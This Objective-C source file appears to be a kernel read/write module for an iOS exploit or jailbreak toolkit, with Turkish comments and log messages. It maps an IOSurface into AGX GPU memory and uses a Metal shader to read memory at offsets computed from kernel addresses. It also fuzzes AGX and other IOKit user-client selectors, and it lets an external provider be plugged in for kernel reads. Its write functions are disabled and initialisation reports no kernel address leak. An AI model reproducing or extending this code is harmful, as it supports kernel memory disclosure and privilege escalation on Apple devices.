#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#include <stdarg.h>
#include <string.h>
#include "kernel_rw.h"
#include "PanicPrevention.h"

static io_connect_t gConn = 0;
static io_connect_t gAgxConn = 0;
static uint32_t gCtrlSid = 0;
static uint32_t gF1Sid = 0;
static IOSurfaceRef gSurf = NULL;
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQueue = nil;
static id<MTLBuffer> gF1Buf = nil;
static id<MTLBuffer> gScratchOutBuf = nil;
static id<MTLComputePipelineState> gRd64Pso = nil;

static uint64_t gAgxVa = 0;
static uint64_t gRawGpuVa = 0;
static uint64_t gAgxSpan = 0;

static const krw_provider_t *gCustomProvider = NULL;
static krw_log_callback_t gKrwLogCb = NULL;
static uint64_t gKernelBase = 0;
static uint64_t gKernelSlide = 0;

void krw_register_provider(const krw_provider_t *provider) {
    gCustomProvider = provider;
}

void krw_set_log_callback(krw_log_callback_t cb) {
    gKrwLogCb = cb;
}

static void observer_log(NSString *fmt, ...) {
    if (!fmt) return;
    va_list args;
    va_start(args, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);

    NSLog(@"[ObserverKRW] %@", msg);
    krw_log_callback_t cb = gKrwLogCb;
    if (cb) {
        NSString *tagged = [NSString stringWithFormat:@"[ObserverKRW] %@", msg];
        cb(tagged.UTF8String);
    }
}

uint64_t krw_get_kernel_base(void) {
    return gKernelBase;
}

uint64_t krw_get_kernel_slide(void) {
    return gKernelSlide;
}

uint64_t krw_get_agx_va(void) {
    return (gRawGpuVa != 0) ? gRawGpuVa : gAgxVa;
}

uint64_t krw_get_agx_span(void) {
    return gAgxSpan;
}

static bool verify_kernel_va_range(uint64_t va) {
    return (va >= 0xFFFFFF8000000000ULL && (va & 0x7ULL) == 0);
}

static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "</dict></plist>\n";
}

static NSString *build_base_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "<key>IOSurfaceSliceCount</key><integer>4</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>256</integer>"
           "<key>IOSurfacePlaneSize</key><integer>16384</integer>"
           "</dict></array></dict></plist>\n";
}

static uint32_t create_surface(io_connect_t conn, NSString *xml, kern_return_t *out_kr) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;

    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    if (!info) return 0;
    size_t isz = 0xc68;

    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    if (out_kr) *out_kr = kr;
    uint32_t sid = (kr == KERN_SUCCESS && isz >= 0x1c) ? *(uint32_t *)(info + 0x18) : 0;
    free(info);
    return sid;
}

static io_service_t find_agx_service(const char **out_name) {
    const char *candidates[] = {
        "AGXAcceleratorG14",
        "AGXAcceleratorG15",
        "AGXAccelerator",
        "AGXAcceleratorG14P"
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(candidates[i]));
        if (svc != 0) {
            if (out_name) *out_name = candidates[i];
            return svc;
        }
    }
    if (out_name) *out_name = "none";
    return 0;
}

static uint64_t agx_map_sid(uint32_t sid,
                            io_connect_t *out_ac,
                            uint64_t *out_span,
                            kern_return_t *out_kr) {
    if (out_ac) *out_ac = 0;
    if (out_span) *out_span = 0;
    if (out_kr) *out_kr = KERN_FAILURE;

    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) return 0;

    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (kr != KERN_SUCCESS) {
        if (out_kr) *out_kr = kr;
        return 0;
    }

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out_buf = calloc(1, 0x1000);
    if (!in || !out_buf) {
        free(in);
        free(out_buf);
        IOServiceClose(ac);
        return 0;
    }

    *(uint32_t *)(in + 0x00) = 0x82;
    *(uint32_t *)(in + 0x38) = sid;

    size_t osz = 0x1000;
    kr = IOConnectCallMethod(ac, 8, NULL, 0, in, 0x100, NULL, NULL, out_buf, &osz);
    uint64_t ga = *(uint64_t *)(out_buf + 0x00);
    uint64_t sp = *(uint64_t *)(out_buf + 0x28);

    free(in);
    free(out_buf);

    if (out_kr) *out_kr = kr;
    if (out_span) *out_span = sp;

    if (kr != KERN_SUCCESS || ga == 0) {
        IOServiceClose(ac);
        return 0;
    }

    if (out_ac) *out_ac = ac;
    return ga;
}

static bool create_read_pipeline(void) {
    if (!gDev) return false;

    NSString *src =
        @"#include <metal_stdlib>\n"
        "using namespace metal;\n"
        "kernel void rd64(device ulong *buf [[buffer(0)]],\n"
        "                 device ulong *out [[buffer(1)]],\n"
        "                 constant long &delta [[buffer(2)]]) {\n"
        "  out[0] = buf[delta / 8];\n"
        "}\n";

    NSError *err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) {
        observer_log(@"Metal library hatası: %@", err);
        return false;
    }

    id<MTLFunction> rd64Func = [lib newFunctionWithName:@"rd64"];
    if (!rd64Func) return false;

    gRd64Pso = [gDev newComputePipelineStateWithFunction:rd64Func error:&err];
    if (!gRd64Pso) return false;

    gScratchOutBuf = [gDev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    return (gScratchOutBuf != nil);
}

static uint64_t raw_gpu_read64_on_buf(id<MTLBuffer> buf, int64_t delta, bool *out_ok) {
    if (out_ok) *out_ok = false;
    if (!buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    @autoreleasepool {
        id<MTLCommandBuffer> cb = [gQueue commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];

        [enc setComputePipelineState:gRd64Pso];
        [enc setBuffer:buf offset:0 atIndex:0];
        [enc setBuffer:gScratchOutBuf offset:0 atIndex:1];
        [enc setBytes:&delta length:sizeof(delta) atIndex:2];
        [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];

        [cb commit];
        [cb waitUntilCompleted];

        if (cb.status == MTLCommandBufferStatusError || !gScratchOutBuf.contents) {
            return 0;
        }

        uint64_t value = 0;
        memcpy(&value, gScratchOutBuf.contents, sizeof(value));
        if (out_ok) *out_ok = true;
        return value;
    }
}

/* 1) 0x18020 ve 0x38000 civarındaki bit/bayt yapısını incele */
static void inspect_bit_byte_neighborhood(id<MTLBuffer> buf,
                                          int64_t centerDelta,
                                          int64_t backSpan,
                                          int64_t fwdSpan,
                                          const char *tag) {
    int64_t startD = centerDelta - backSpan;
    int64_t endD = centerDelta + fwdSpan;
    if (startD < 0) startD = 0;

    for (int64_t d = startD; d <= endD; d += 8) {
        bool ok = false;
        uint64_t v = raw_gpu_read64_on_buf(buf, d, &ok);
        if (!ok) break;
        if (v == 0) continue;

        uint8_t b[8];
        memcpy(b, &v, sizeof(b));
        uint32_t lo32 = (uint32_t)(v & 0xFFFFFFFFULL);
        uint32_t hi32 = (uint32_t)(v >> 32);

        observer_log(@"[%s] d=0x%llx val=0x%016llx lo=0x%08x hi=0x%08x bytes=%02x.%02x.%02x.%02x.%02x.%02x.%02x.%02x",
                     tag, (uint64_t)d, v, lo32, hi32,
                     b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]);
    }
}

/* 2) AGX istemci tipleri (0..4) ve seçiciler (0..16) */
static void probe_agx_clients_and_selectors(uint32_t sid) {
    const char *svcName = "none";
    for (uint32_t openType = 0; openType <= 4; openType++) {
        io_service_t agx = find_agx_service(&svcName);
        if (!agx) break;

        io_connect_t ac = 0;
        kern_return_t openKr = IOServiceOpen(agx, mach_task_self(), openType, &ac);
        IOObjectRelease(agx);
        if (openKr != KERN_SUCCESS || ac == 0) continue;

        uint32_t nonUnsuppCnt = 0;
        uint32_t successCnt = 0;

        for (uint32_t sel = 0; sel <= 16; sel++) {
            uint8_t in[0x100];
            uint8_t out[0x200];
            memset(in, 0, sizeof(in));
            memset(out, 0, sizeof(out));

            *(uint32_t *)(in + 0x00) = 0x82;
            *(uint32_t *)(in + 0x38) = sid;

            uint64_t inSc[2] = { (uint64_t)sid, 0 };
            uint64_t outSc[4] = { 0 };
            uint32_t outScCnt = 4;
            size_t outSz = sizeof(out);

            kern_return_t kr = IOConnectCallMethod(ac, sel, inSc, 2, in, sizeof(in),
                                                   outSc, &outScCnt, out, &outSz);
            if (kr != kIOReturnUnsupported) {
                nonUnsuppCnt++;
                if (kr == KERN_SUCCESS) successCnt++;
                uint64_t o0 = *(uint64_t *)(out + 0x00);
                uint64_t o28 = *(uint64_t *)(out + 0x28);
                if (nonUnsuppCnt <= 8) {
                    observer_log(@"[AGXProbe] type=%u sel=%u kr=0x%x sc0=0x%llx o0=0x%llx o28=0x%llx",
                                 openType, sel, kr, outSc[0], o0, o28);
                }
            }
        }

        if (nonUnsuppCnt > 0 || successCnt > 0) {
            observer_log(@"[AGXProbeSummary] svc=%s type=%u nonUnsupp=%u success=%u",
                         svcName, openType, nonUnsuppCnt, successCnt);
        }
        IOServiceClose(ac);
    }
}

/* 3) Diğer IOKit yüzey ve bellek servisleri */
static void probe_other_iokit_paths(uint32_t sid) {
    const char *iokitClasses[] = {
        "IOAccelerator",
        "AppleJPEGDriver",
        "IOMobileFramebuffer",
        "IOMobileFramebufferAP"
    };

    for (size_t i = 0; i < sizeof(iokitClasses) / sizeof(iokitClasses[0]); i++) {
        io_service_t s = IOServiceGetMatchingService(0, IOServiceMatching(iokitClasses[i]));
        if (!s) continue;

        io_connect_t c = 0;
        kern_return_t openKr = IOServiceOpen(s, mach_task_self(), 0, &c);
        IOObjectRelease(s);

        if (openKr != KERN_SUCCESS || c == 0) {
            observer_log(@"[IOKitPath] cls=%s openKr=0x%x", iokitClasses[i], openKr);
            continue;
        }

        uint64_t inSc[1] = { (uint64_t)sid };
        uint64_t outSc[2] = { 0 };
        uint32_t outScCnt = 2;
        uint8_t outSt[0x80] = { 0 };
        size_t outStSz = sizeof(outSt);

        kern_return_t kr0 = IOConnectCallMethod(c, 0, inSc, 1, &sid, sizeof(sid),
                                                outSc, &outScCnt, outSt, &outStSz);
        observer_log(@"[IOKitPath] cls=%s open=ok sel0_kr=0x%x sc0=0x%llx st0=0x%llx",
                     iokitClasses[i], kr0, outSc[0], *(uint64_t *)(outSt + 0x00));
        IOServiceClose(c);
    }
}

int krw_init(void) {
    if (gKernelBase != 0 && verify_kernel_va_range(gKernelBase)) return KRW_SUCCESS;

    if (gCustomProvider != NULL && gCustomProvider->init != NULL) {
        observer_log(@"Özel krw_provider aktif; provider->init çağrılıyor.");
        uint64_t kbase = 0;
        uint64_t kslide = 0;
        int ret = gCustomProvider->init(&kbase, &kslide);
        if (ret != KRW_SUCCESS) return ret;
        if (!verify_kernel_va_range(kbase)) {
            if (gCustomProvider->cleanup) gCustomProvider->cleanup();
            return KRW_ERR_NO_KVA_LEAK;
        }
        gKernelBase = kbase;
        gKernelSlide = kslide;
        gAgxVa = kbase;
        return KRW_SUCCESS;
    }

    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        observer_log(@"IOSurfaceRoot servisi bulunamadı.");
        return KRW_ERR_SERVICE_NOT_FOUND;
    }

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &gConn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        observer_log(@"IOSurfaceRoot IOServiceOpen başarısız: kr=0x%x", kr);
        return KRW_ERR_OPEN_FAILED;
    }

    kern_return_t surfKr = KERN_SUCCESS;
    gCtrlSid = create_surface(gConn, normal_xml(), &surfKr);
    observer_log(@"Kontrol yüzey sid=%u kr=0x%x", gCtrlSid, surfKr);
    if (!gCtrlSid) {
        return KRW_ERR_SURFACE_CREATE;
    }

    gDev = MTLCreateSystemDefaultDevice();
    gQueue = [gDev newCommandQueue];
    if (!gDev || !gQueue || !create_read_pipeline()) {
        observer_log(@"Metal pipeline/device oluşturulamadı.");
        return KRW_ERR_METAL;
    }

    uint32_t sid = create_surface(gConn, build_base_xml(), &surfKr);
    if (!sid) {
        observer_log(@"Analiz yüzeyi oluşturulamadı: kr=0x%x", surfKr);
        return KRW_ERR_SURFACE_CREATE;
    }

    IOSurfaceRef surf = IOSurfaceLookup(sid);
    if (!surf) {
        observer_log(@"IOSurfaceLookup(%u) başarısız.", sid);
        return KRW_ERR_SURFACE_CREATE;
    }

    void *base = IOSurfaceGetBaseAddress(surf);
    size_t alloc = IOSurfaceGetAllocSize(surf);
    id<MTLBuffer> buf = [gDev newBufferWithBytesNoCopy:base
                                               length:alloc
                                              options:MTLResourceStorageModeShared
                                          deallocator:nil];

    io_connect_t ac = 0;
    uint64_t span = 0;
    kern_return_t mapKr = KERN_FAILURE;
    uint64_t ga = agx_map_sid(sid, &ac, &span, &mapKr);
    observer_log(@"Analiz yüzeyi sid=%u alloc=0x%zx -> ga=0x%llx span=0x%llx mapKr=0x%x",
                 sid, alloc, ga, span, mapKr);

    if (ga != 0 && ac != 0 && buf != nil) {
        inspect_bit_byte_neighborhood(buf, 0x18020, 0x10, 0x90, "BitByte18k");
        inspect_bit_byte_neighborhood(buf, 0x38000, 0x10, 0x30, "BitByte38k");
    }

    probe_agx_clients_and_selectors(sid);
    probe_other_iokit_paths(sid);

    if (gSurf) CFRelease(gSurf);
    if (gAgxConn) IOServiceClose(gAgxConn);
    gSurf = surf;
    gF1Sid = sid;
    gF1Buf = buf;
    gAgxConn = ac;
    gRawGpuVa = ga;
    gAgxSpan = span;
    gAgxVa = ga;

    return KRW_ERR_NO_KVA_LEAK;
}

uint64_t kread64(uint64_t kaddr) {
    if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL) {
        if (!pp_validate_kernel_address(kaddr)) return 0;
        if (!pp_acquire_execution_lock()) return 0;
        uint64_t val = gCustomProvider->kread64(kaddr);
        pp_release_execution_lock();
        return val;
    }

    if (!gF1Buf || !gRd64Pso || !gQueue) return 0;
    if (!pp_validate_kernel_address(kaddr)) return 0;
    if (!pp_acquire_execution_lock()) return 0;

    int64_t delta = (int64_t)(kaddr - gAgxVa);
    bool ok = false;
    uint64_t value = raw_gpu_read64_on_buf(gF1Buf, delta, &ok);

    pp_release_execution_lock();
    return ok ? value : 0;
}

bool kwrite64(uint64_t kaddr, uint64_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite64 engellendi.");
    return false;
}

uint32_t kread32(uint64_t kaddr) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t val64 = kread64(aligned);
    return (kaddr & 0x4ULL) ? (uint32_t)(val64 >> 32) : (uint32_t)(val64 & 0xFFFFFFFFULL);
}

bool kwrite32(uint64_t kaddr, uint32_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite32 engellendi.");
    return false;
}

void krw_cleanup(void) {
    if (gCustomProvider != NULL && gCustomProvider->cleanup != NULL) {
        gCustomProvider->cleanup();
    }

    if (gSurf) {
        CFRelease(gSurf);
        gSurf = NULL;
    }
    gScratchOutBuf = nil;
    gF1Buf = nil;
    gRd64Pso = nil;
    gQueue = nil;
    gDev = nil;

    if (gAgxConn) {
        IOServiceClose(gAgxConn);
        gAgxConn = 0;
    }
    if (gConn) {
        IOServiceClose(gConn);
        gConn = 0;
    }
    gCtrlSid = 0;
    gF1Sid = 0;
    gAgxVa = 0;
    gRawGpuVa = 0;
    gAgxSpan = 0;
    gKernelBase = 0;
    gKernelSlide = 0;
}
